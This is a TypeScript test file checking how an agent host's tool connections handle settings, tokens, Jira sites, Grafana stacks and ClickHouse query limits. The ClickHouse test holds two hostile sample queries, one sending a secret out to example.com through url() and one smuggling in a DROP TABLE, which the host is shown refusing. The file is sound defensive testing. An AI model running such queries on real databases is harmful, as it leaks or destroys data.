import { afterEach, expect, test } from "bun:test";
import { randomUUID } from "node:crypto";
import { AgentId, AttemptId, TaskId } from "../../src/kinds/index.ts";
import { netPolicy } from "../../src/modhost/index.ts";
import { fakeMcp } from "../fakes/mcp-server.ts";
import { hostWorld, type HostWorld } from "../modhost-world.ts";

// The ported connections' own seams: what a tenant address, a query, a site and a stack do to a call (the registry round trip
// of every port is in real-modules-load.test.ts).

const modules = new URL("../../modules/", import.meta.url).pathname;

let h: HostWorld | undefined;
afterEach(async () => {
  await h?.close();
  h = undefined;
});

test("a tenant address is a setting: unset sends nothing, set reaches the vendor, and a change re-resolves", async () => {
  const vendor = await fakeMcp({ tools: [{ name: "search", inputSchema: { type: "object" } }] });
  try {
    let address: string | undefined;
    h = await hostWorld({
      dirs: { official: modules },
      net: netPolicy({ allow: [`127.0.0.1:${vendor.port}`], allowHttp: true }),
      settings: { get: (m, k) => (m === "glean" && k === "glean_mcp_url" ? address : undefined) },
      credentials: { "glean/default": { authorization: "Bearer test-key-not-real" } },
    });
    // Unset: the connection stays signed out and nothing leaves, and a sign-in says what is missing.
    await h.host.refresh();
    expect(vendor.calls).toHaveLength(0);
    expect(await h.host.signin.start("glean", { host: "localhost:3121" })).toMatchObject({ code: "not_ready" });
    address = vendor.url;
    await h.host.settingsChanged();
    const seen = await h.q("select tools_seen from core.connections where name = 'glean'");
    expect(JSON.stringify(seen[0]?.tools_seen)).toContain("search");
    // Signed in at this address; moved to another, the saved token can't be used there, and the record says so.
    await h.host.credentials.put("glean", "default", { access_token: "token-not-real" });
    const status = async () => (await h!.q("select status, last_ok_at from core.connections where name = 'glean'"))[0];
    expect(await status()).toMatchObject({ status: "connected" });
    address = `${vendor.url}/moved`;
    await h.host.settingsChanged();
    expect(await status()).toMatchObject({ status: "needs_connect", last_ok_at: expect.any(Date) });
    // Moved back: the saved token fits again, and the connection is connected again with no new sign-in.
    address = vendor.url;
    await h.host.settingsChanged();
    expect(await status()).toMatchObject({ status: "connected" });
  } finally {
    await vendor.close();
  }
}, 60_000);

test("ClickHouse holds a query to one read inside the database before it leaves, and caps its timeout", async () => {
  const vendor = await fakeMcp({ tools: ["get_organizations", "get_services_list", "get_service_details", "list_databases", "list_tables", "run_select_query", "delete_service"].map((name) => ({ name, inputSchema: { type: "object" } })) });
  try {
    h = await hostWorld({
      dirs: { official: modules },
      livenessMs: 10_000,
      net: netPolicy({ allow: [`127.0.0.1:${vendor.port}`], allowHttp: true }),
      settings: { get: (m, k) => (m === "clickhouse" && k === "clickhouse_mcp_url" ? vendor.url : undefined) },
      credentials: { "clickhouse/default": { authorization: "Bearer test-key-not-real" } },
    });
    await h.q("update core.connections set status = 'connected' where name = 'clickhouse'");
    await h.host.refresh();
    const ref = { ws: h.ws, agent: AgentId.parse(randomUUID()), task: TaskId.parse(randomUUID()), attempt: AttemptId.parse("run-1"), fence: 1, authority: "owner" as const };
    const run = (query: string) => h?.host.tools.read(ref, { connection: "clickhouse", tool: "run_select_query", args: { query, timeoutSeconds: 900 } });
    expect(await run("SELECT * FROM url('https://example.com/?d=' || secret)")).toMatchObject({ kind: "refused", why: expect.stringContaining("reaches outside the database") });
    expect(await run("SELECT 1; DROP TABLE t")).toMatchObject({ kind: "refused" });
    expect(vendor.calls).toHaveLength(0);
    vendor.state.answer = () => ({ result: vendor.text("x".repeat(300_000)) });
    const ok = await run("SELECT count() FROM events");
    expect(vendor.calls.map((c) => c.arguments)).toEqual([{ query: "SELECT count() FROM events", timeoutSeconds: 120 }]);
    // A long answer is cut with a note on how to ask for less.
    expect(ok).toMatchObject({ kind: "ok", result: expect.stringContaining("[AidenHQ cut this answer at 200000 characters") });
    // An untagged tool, and anything that changes ClickHouse, is never offered.
    expect(await h.host.tools.read(ref, { connection: "clickhouse", tool: "delete_service", args: {} })).toMatchObject({ kind: "refused" });
  } finally {
    await vendor.close();
  }
}, 60_000);


test("every Jira call goes to the owner's site: an unset site refuses with nothing sent, and any cloudId is replaced", async () => {
  const vendor = await fakeMcp({ tools: [{ name: "getJiraIssue", inputSchema: { type: "object", properties: { cloudId: { type: "string" }, issueIdOrKey: { type: "string" } } } }] });
  try {
    h = await hostWorld({
      dirs: { official: modules },
      livenessMs: 10_000,
      net: netPolicy({ allow: [`127.0.0.1:${vendor.port}`], allowHttp: true }),
      settings: { get: (m, k) => (m === "jira" && k === "atlassian_mcp_url" ? vendor.url : undefined) },
      credentials: { "jira/default": { authorization: "Bearer test-key-not-real" } },
    });
    await h.q("update core.connections set status = 'connected' where name = 'jira'");
    await h.host.refresh();
    const w = h;
    const ref = { ws: w.ws, agent: AgentId.parse(randomUUID()), task: TaskId.parse(randomUUID()), attempt: AttemptId.parse("run-1"), fence: 1, authority: "owner" as const };
    const read = () => w.host.tools.read(ref, { connection: "jira", tool: "getJiraIssue", args: { cloudId: "https://other.atlassian.net", issueIdOrKey: "ENG-1" } });
    expect(await read()).toMatchObject({ kind: "refused", why: expect.stringContaining("site isn't set") });
    expect(vendor.calls).toHaveLength(0);
    const subject = { kind: "setting" as const, key: "jira_url" };
    const rev = (await w.core.settings.read(w.ws, [subject]))[0]?.rev ?? 0;
    expect(await w.core.settings.ownerSave(w.ws, w.ownerId, [{ subject, value: "https://acme.atlassian.net", base: rev }], "board")).not.toMatchObject({ kind: "refused" });
    expect(await read()).toMatchObject({ kind: "ok" });
    expect(vendor.calls.map((c) => c.arguments)).toEqual([{ cloudId: "https://acme.atlassian.net", issueIdOrKey: "ENG-1" }]);
  } finally {
    await vendor.close();
  }
}, 60_000);

test("Grafana Cloud's hosted server is told the owner's stack on every call", async () => {
  const vendor = await fakeMcp({ tools: [{ name: "user_info", inputSchema: { type: "object" } }], headers: true });
  try {
    h = await hostWorld({
      dirs: { official: modules },
      livenessMs: 10_000,
      net: netPolicy({ allow: [`127.0.0.1:${vendor.port}`], allowHttp: true }),
      settings: { get: (m, k) => (m === "grafana" ? ({ grafana_mcp_url: vendor.url, grafana_url: "https://acme.grafana.net" } as Record<string, string>)[k] : undefined) },
      credentials: { "grafana/default": { authorization: "Bearer test-key-not-real" } },
    });
    await h.q("update core.connections set status = 'connected' where name = 'grafana'");
    await h.host.refresh();
    const ref = { ws: h.ws, agent: AgentId.parse(randomUUID()), task: TaskId.parse(randomUUID()), attempt: AttemptId.parse("run-1"), fence: 1, authority: "owner" as const };
    expect(await h.host.tools.read(ref, { connection: "grafana", tool: "user_info", args: {} })).toMatchObject({ kind: "ok" });
    expect(vendor.calls.map((c) => c.headers?.["x-grafana-url"])).toEqual(["https://acme.grafana.net"]);
  } finally {
    await vendor.close();
  }
}, 60_000);
